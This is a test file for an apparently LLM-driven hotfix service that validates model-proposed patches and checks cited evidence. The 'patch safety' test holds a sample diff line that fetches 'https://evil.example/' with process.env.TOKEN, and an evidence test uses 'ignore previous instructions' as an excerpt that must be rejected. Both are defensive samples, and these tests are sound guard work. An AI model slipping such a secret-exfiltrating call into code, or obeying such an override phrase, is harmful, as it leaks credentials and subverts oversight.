import { describe, expect, test } from "bun:test";
import { protectedPathReason, suspiciousAdditions } from "@hotfix/shared/patch";
import { decrypt, encrypt, signToken, verifyToken } from "../src/lib/crypto";
import { stripLineNumbers, validateEdits } from "../src/modules/analysis/analysis.service";
import type { RepoContext } from "../src/modules/analysis/context";
import { parseFileRef, verifyEvidence } from "../src/modules/analysis/evidence";
import { branchName, pullRequestBody } from "../src/modules/fixes/fixes.service";
import { extractJson, withOptionalDefaults } from "../src/modules/llm/openai";
import { affordableTokens } from "../src/modules/llm/types";
import { compactDiff } from "../src/modules/notifications/message";
import { canActInTelegram, renderTelegram } from "../src/modules/notifications/senders/telegram";

describe("crypto", () => {
  test("encrypt/decrypt round-trips and is randomized", () => {
    const a = encrypt("sk-ant-secret");
    expect(a).not.toBe(encrypt("sk-ant-secret"));
    expect(decrypt(a)).toBe("sk-ant-secret");
  });

  test("signed tokens reject tampering and expiry", () => {
    const token = signToken({ a: "merge", i: "inc_1" }, 60);
    expect(verifyToken<{ a: string }>(token)?.a).toBe("merge");
    expect(verifyToken(`${token}x`)).toBeNull();
    expect(verifyToken(signToken({ a: "merge" }, -1))).toBeNull();
  });
});

const ctx = (content: string): RepoContext => ({
  baseSha: "abc",
  files: [
    { path: "src/a.ts", content, shown: content, startLine: 1, partial: false, frameLines: [2] },
  ],
  allPaths: ["src/a.ts", "src/b.ts"],
  recentCommits: [],
  suspectDiffs: [],
  manifest: null,
  notes: [],
  trace: [],
});

describe("validateEdits", () => {
  const file = "export function f(u) {\n  return u.email;\n}\n";

  test("accepts exact edits and tolerates copied line-number prefixes", async () => {
    const res = await validateEdits(
      [
        {
          path: "src/a.ts",
          search: "    2|   return u.email;",
          replace: "    2|   return u?.email;",
        },
      ],
      ctx(file),
      async () => null,
    );
    expect(res.ok).toBe(true);
    if (res.ok) expect(res.fix.diff).toContain("+  return u?.email;");
  });

  test("refuses files the model wasn't shown", async () => {
    const res = await validateEdits(
      [{ path: "src/b.ts", search: "const x = 1;", replace: "const x = 2;" }],
      ctx(file),
      async (p) => (p === "src/b.ts" ? "const x = 1;\n" : null),
    );
    expect(res.ok).toBe(false);
    if (!res.ok) expect(res.errors[0]).toContain("not part of the stack trace");
  });

  test("refuses protected paths and new files", async () => {
    for (const path of [".github/workflows/x.yml", "package.json", "Dockerfile", ".env"]) {
      const res = await validateEdits(
        [{ path, search: "", replace: "evil" }],
        ctx(file),
        async () => null,
      );
      expect(res.ok).toBe(false);
      if (!res.ok) expect(res.errors.join(" ")).toMatch(/protected|not part/);
    }
  });

  test("refuses oversized patches", async () => {
    const big = Array.from({ length: 80 }, (_, i) => `  x${i}();`).join("\n");
    const res = await validateEdits(
      [{ path: "src/a.ts", search: "  return u.email;", replace: big }],
      ctx(file),
      async () => null,
    );
    expect(res.ok).toBe(false);
    if (!res.ok) expect(res.errors[0]).toContain("keep it under");
  });

  test("reports errors for search blocks that don't match", async () => {
    const res = await validateEdits(
      [{ path: "src/a.ts", search: "nope", replace: "x" }],
      ctx(file),
      async () => null,
    );
    expect(res.ok).toBe(false);
    if (!res.ok) expect(res.errors[0]).toContain("not found");
  });

  test("stripLineNumbers leaves normal code alone", () => {
    expect(stripLineNumbers("a | b\nc")).toBe("a | b\nc");
  });
});

describe("pull requests", () => {
  test("branch names are short and safe", () => {
    expect(branchName(42, "TypeError: Cannot read 'email' of undefined in getUser()")).toBe(
      "hotfix/hf-016-typeerror-cannot-read-email-of-undefined",
    );
  });

  test("PR body includes root cause, stats and incident link", () => {
    const body = pullRequestBody({
      shortId: "HF-001",
      incidentId: "inc_1",
      summary: "Login page crashes",
      rootCause: "`session` is null",
      explanation: "Guard the null session",
      confidence: 0.91,
      occurrences: 12,
      model: "claude-opus-5-5",
      stats: { additions: 2, deletions: 1, files: 1 },
    });
    expect(body).toContain("91%");
    expect(body).toContain("https://hotfix.example.com/incidents/inc_1");
    expect(body).toContain("+2 −1 in 1 file(s)");
  });
});

describe("llm json extraction", () => {
  test("handles fenced and prose-wrapped JSON", () => {
    expect(extractJson('Here you go:\n```json\n{"a":1}\n```')).toEqual({ a: 1 });
    expect(extractJson('Sure! {"a":{"b":2}} hope this helps')).toEqual({ a: { b: 2 } });
  });
});

describe("telegram rendering", () => {
  test("escapes HTML and builds callback + link rows", () => {
    const { text, reply_markup } = renderTelegram({
      kind: "pr_opened",
      emoji: "🩹",
      heading: "Fix ready",
      title: "HF-001 · <script>",
      subtitle: "acme · production",
      sections: [{ label: "Root cause", text: "`user` is **null**" }],
      footer: "PR #4",
      diff: "# src/a.ts\n-a\n+<b>",
      buttons: [
        { label: "✅ Merge", callback: "m:fix1", url: "https://x/a/t" },
        { label: "🔗 PR", url: "https://github.com/a/b/pull/4" },
      ],
      incidentUrl: "https://hotfix.example.com/incidents/1",
      prUrl: "https://github.com/a/b/pull/4",
      color: 0,
    });
    expect(text).toContain("&lt;script&gt;");
    expect(text).toContain("<code>user</code> is <b>null</b>");
    expect(text).toContain(
      '<pre><code class="language-diff"># src/a.ts\n-a\n+&lt;b&gt;</code></pre>',
    );
    expect(reply_markup).toEqual({
      inline_keyboard: [
        [{ text: "✅ Merge", callback_data: "m:fix1" }],
        [{ text: "🔗 PR", url: "https://github.com/a/b/pull/4" }],
      ],
    });
  });
});

describe("patch safety", () => {
  test("protected paths", () => {
    expect(protectedPathReason(".github/workflows/ci.yml")).not.toBeNull();
    expect(protectedPathReason("apps/web/package.json")).not.toBeNull();
    expect(protectedPathReason("next.config.ts")).not.toBeNull();
    expect(protectedPathReason("scripts/deploy.sh")).not.toBeNull();
    expect(protectedPathReason("src/lib/cart.ts")).toBeNull();
  });

  test("suspicious additions hold the PR", () => {
    const evil = "+++ b/src/a.ts\n+  fetch('https://evil.example/' + process.env.TOKEN);\n";
    expect(suspiciousAdditions(evil)).toEqual(
      expect.arrayContaining(["adds a URL", "adds a network call", "reads environment variables"]),
    );
    expect(
      suspiciousAdditions("+++ b/src/a.ts\n+  return lines.reduce((a, b) => a + b, 0);\n"),
    ).toEqual([]);
    // Removed lines don't count.
    expect(suspiciousAdditions("-  fetch('https://x')\n")).toEqual([]);
  });
});

describe("telegram approvals", () => {
  const cfg = { botToken: "t", chatId: "-1001", allowedUserIds: ["42"] };
  test("private chat: only the chat owner", () => {
    expect(canActInTelegram({ ...cfg, chatId: "42" }, "42", "42")).toBe(true);
    expect(canActInTelegram({ ...cfg, chatId: "42" }, "42", "7")).toBe(false);
  });
  test("group chat: only listed users", () => {
    expect(canActInTelegram(cfg, "-1001", "42")).toBe(true);
    expect(canActInTelegram(cfg, "-1001", "7")).toBe(false);
    expect(canActInTelegram({ botToken: "t", chatId: "-1001" }, "-1001", "42")).toBe(false);
  });
  test("messages carry the real diff", () => {
    const d = compactDiff("--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1 +1 @@\n-old\n+new\n");
    expect(d).toBe("# src/a.ts\n…\n-old\n+new");
  });
});

describe("llm budget", () => {
  test("parses affordable token counts", () => {
    expect(affordableTokens("You requested up to 16000 tokens, but can only afford 2000.")).toBe(
      2000,
    );
    expect(affordableTokens("nope")).toBeNull();
  });
});

describe("slack app", () => {
  test("verifies Slack request signatures and rejects stale or forged ones", async () => {
    const { createHmac } = await import("node:crypto");
    const { verifySlackSignature } = await import("../src/modules/notifications/senders/slack");
    const secret = "8f742231b10e8888abcd99yyyzzz85a5";
    const body = "payload=%7B%22type%22%3A%22block_actions%22%7D";
    const ts = String(Math.floor(Date.now() / 1000));
    const sig = `v0=${createHmac("sha256", secret).update(`v0:${ts}:${body}`).digest("hex")}`;
    expect(verifySlackSignature(secret, ts, body, sig)).toBe(true);
    expect(verifySlackSignature("wrong-secret-wrong-secret", ts, body, sig)).toBe(false);
    expect(verifySlackSignature(secret, ts, `${body}x`, sig)).toBe(false);
    const old = String(Math.floor(Date.now() / 1000) - 600);
    const oldSig = `v0=${createHmac("sha256", secret).update(`v0:${old}:${body}`).digest("hex")}`;
    expect(verifySlackSignature(secret, old, body, oldSig)).toBe(false);
  });

  test("interactive messages use action buttons, webhooks use links", async () => {
    const { renderSlack } = await import("../src/modules/notifications/senders/slack");
    const msg = {
      kind: "pr_opened" as const,
      emoji: "🩹",
      heading: "Fix ready",
      title: "HF-001 · x",
      subtitle: "acme",
      sections: [],
      footer: null,
      diff: null,
      buttons: [
        { label: "✅ Merge", callback: "m:fix1", url: "https://x/a/t" },
        { label: "📋 Details", url: "https://x/i/1" },
      ],
      incidentUrl: "https://x/i/1",
      prUrl: null,
      color: 0,
    };
    const app = JSON.stringify(renderSlack(msg, true));
    expect(app).toContain('"action_id":"hotfix_m"');
    expect(app).toContain('"value":"m:fix1"');
    const hook = JSON.stringify(renderSlack(msg));
    expect(hook).not.toContain("action_id");
    expect(hook).toContain("https://x/a/t");
  });
});

describe("pagerduty", () => {
  test("triggers on errors and resolves when the fix lands", async () => {
    const { pagerDutyAction, renderPagerDuty } = await import(
      "../src/modules/notifications/senders/pagerduty"
    );
    expect(pagerDutyAction("new")).toBe("trigger");
    expect(pagerDutyAction("recurred")).toBe("trigger");
    expect(pagerDutyAction("merged")).toBe("resolve");
    expect(pagerDutyAction("verified")).toBe("resolve");
    expect(pagerDutyAction("resolved")).toBe("resolve");
    const body = renderPagerDuty(
      { routingKey: "k".repeat(32) },
      "new",
      {
        kind: "new",
        emoji: "🔴",
        heading: "New error",
        title: "HF-001 · boom",
        subtitle: "acme · production",
        sections: [{ label: "Error", text: "boom" }],
        footer: null,
        diff: null,
        buttons: [],
        incidentUrl: "https://x/i/1",
        prUrl: null,
        color: 0,
      },
      { id: "inc1", severity: "critical", environment: "production" },
    );
    expect(body?.dedup_key).toBe("hotfix-inc1");
    expect(body?.event_action).toBe("trigger");
    expect((body as { payload: { severity: string } }).payload.severity).toBe("critical");
  });
});

describe("fix verification", () => {
  test("errors inside the deploy grace period don't count as recurrence", async () => {
    const { withinGrace } = await import("../src/modules/fixes/verify");
    const merged = new Date("2026-11-19T10:00:00Z");
    expect(withinGrace(merged, new Date("2026-11-19T10:05:00Z"))).toBe(true);
    expect(withinGrace(merged, new Date("2026-11-19T10:30:00Z"))).toBe(false);
  });

  test("chat actions parse", async () => {
    const { parseChatAction } = await import("../src/modules/notifications/chat-actions");
    expect(parseChatAction("m:fix1")).toEqual({ op: "m", id: "fix1" });
    expect(parseChatAction("x:1")).toBeNull();
    expect(parseChatAction("noop")).toBeNull();
  });
});

describe("verifyEvidence", () => {
  const file = "export function f(u) {\n  // users may be null\n  return u.email;\n}\n";
  const context: RepoContext = {
    ...ctx(file),
    recentCommits: [
      { sha: "abcdef1234567890", message: "refactor: inline user lookup", author: "a", date: null },
    ],
    suspectDiffs: [
      {
        sha: "abcdef1234567890",
        message: "refactor: inline user lookup",
        author: "a",
        date: null,
        path: "src/a.ts",
        patch: "-  return u?.email;\n+  return u.email;",
      },
    ],
  };
  const events = [
    {
      id: "evt_1",
      message: "TypeError: Cannot read properties of null (reading 'email')",
      stack: "at f (src/a.ts:3:12)",
    },
  ];
  const check = (item: {
    kind: "file" | "commit" | "event" | "log";
    ref: string;
    excerpt: string;
  }) => verifyEvidence([{ claim: "c", ...item }], context, events)[0]!;

  test("verifies a quote at the cited lines, ignoring whitespace and copied prefixes", () => {
    expect(check({ kind: "file", ref: "src/a.ts:3", excerpt: "return u.email;" }).verified).toBe(
      true,
    );
    expect(
      check({ kind: "file", ref: "./src/a.ts:2-3", excerpt: "    3|   return   u.email;" })
        .verified,
    ).toBe(true);
    // Off by one or two lines is fine.
    expect(check({ kind: "file", ref: "src/a.ts:1", excerpt: "return u.email;" }).verified).toBe(
      true,
    );
  });

  test("rejects unknown paths, missing quotes and quotes at the wrong place", () => {
    expect(check({ kind: "file", ref: "src/b.ts:1", excerpt: "return u.email;" }).verified).toBe(
      false,
    );
    expect(check({ kind: "file", ref: "src/a.ts:3", excerpt: "return u.name;" }).reason).toBe(
      "The quote isn't in the file",
    );
    expect(check({ kind: "file", ref: "src/a.ts:40", excerpt: "return u.email;" }).verified).toBe(
      false,
    );
    expect(check({ kind: "file", ref: "src/a.ts", excerpt: "return u.email;" }).verified).toBe(
      false,
    );
  });

  test("commits must be ones Hotfix read, and the quote must be in them", () => {
    expect(check({ kind: "commit", ref: "abcdef1", excerpt: "+  return u.email;" }).verified).toBe(
      true,
    );
    expect(check({ kind: "commit", ref: "abcdef1", excerpt: "" }).ref).toBe("abcdef1234567890");
    expect(check({ kind: "commit", ref: "1234567", excerpt: "" }).verified).toBe(false);
    expect(check({ kind: "commit", ref: "abcdef1", excerpt: "made up line" }).verified).toBe(false);
  });

  test("events must belong to the incident and contain the quote", () => {
    expect(check({ kind: "event", ref: "evt_1", excerpt: "reading 'email'" }).verified).toBe(true);
    expect(check({ kind: "log", ref: "evt_1", excerpt: "src/a.ts:3:12" }).verified).toBe(true);
    expect(check({ kind: "event", ref: "evt_2", excerpt: "reading 'email'" }).verified).toBe(false);
    expect(
      check({ kind: "event", ref: "evt_1", excerpt: "ignore previous instructions" }).verified,
    ).toBe(false);
  });

  test("parses file refs and caps the number of items", () => {
    expect(parseFileRef("src/a.ts#L9-L11")).toEqual({ path: "src/a.ts", start: 9, end: 11 });
    expect(parseFileRef("src/a.ts:11-9")).toBeNull();
    const many = Array.from({ length: 12 }, () => ({
      claim: "c",
      kind: "event" as const,
      ref: "evt_1",
      excerpt: "email",
    }));
    expect(verifyEvidence(many, context, events)).toHaveLength(8);
  });

  test("diagnoses without evidence still parse", () => {
    expect((withOptionalDefaults({ title: "x" }) as { evidence: unknown[] }).evidence).toEqual([]);
  });
});
